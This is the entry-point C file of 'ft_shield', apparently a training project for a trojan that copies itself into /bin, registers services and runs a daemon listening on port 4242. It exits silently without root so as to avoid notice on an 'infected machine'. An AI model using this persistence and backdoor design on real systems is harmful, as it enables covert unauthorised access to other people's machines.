/*
** ==========================================================================
** main.c - Entry point for ft_shield
** ==========================================================================
**
** Determines execution mode based on our binary's location:
**
**   Path == /bin/ft_shield  →  DAEMON MODE
**     The installed binary runs as a background daemon, listens on 4242.
**
**   Path != /bin/ft_shield  →  INSTALLER MODE
**     The original binary copies itself to /bin, creates services,
**     prints login, and starts the daemon.
**
** The binary MUST be run as root (uid 0).  If not root, it silently
** exits with code 1 — no error message on the infected machine.
*/

#include "ft_shield.h"

int	main(int argc, char **argv)
{
	char	exe_path[PATH_MAX];
	char	resolved_install[PATH_MAX];
	ssize_t	len;
	int		is_installed;

	(void)argc;
	(void)argv;

	/*
	** Security check: must be root.
	** getuid() returns the real user ID of the calling process.
	** Root UID is always 0.
	*/
	if (getuid() != 0)
		return (1);

	/*
	** Determine our binary's absolute path by reading /proc/self/exe.
	** This symlink always points to the executable of the current process.
	** We use this to decide if we are the installed daemon or the installer.
	*/
	len = readlink("/proc/self/exe", exe_path, sizeof(exe_path) - 1);
	if (len < 0)
		return (1);
	exe_path[len] = '\0';

	/*
	** Check if we are the installed binary.
	**
	** CRITICAL: On modern Linux (Kali, Debian 12+, Ubuntu 20.04+),
	** /bin is a SYMLINK to /usr/bin.  When we exec /bin/ft_shield,
	** the kernel resolves the symlink, so readlink("/proc/self/exe")
	** returns "/usr/bin/ft_shield" — NOT "/bin/ft_shield".
	**
	** We must compare against BOTH the literal path and the
	** resolved (realpath) path, otherwise the daemon never starts
	** and the installer loops infinitely.
	*/
	is_installed = (strcmp(exe_path, INSTALL_PATH) == 0);
	if (!is_installed)
	{
		if (realpath(INSTALL_PATH, resolved_install) != NULL)
			is_installed = (strcmp(exe_path, resolved_install) == 0);
	}

	if (is_installed)
		ft_shield_daemon_start();
	else
		ft_shield_install();

	return (0);
}
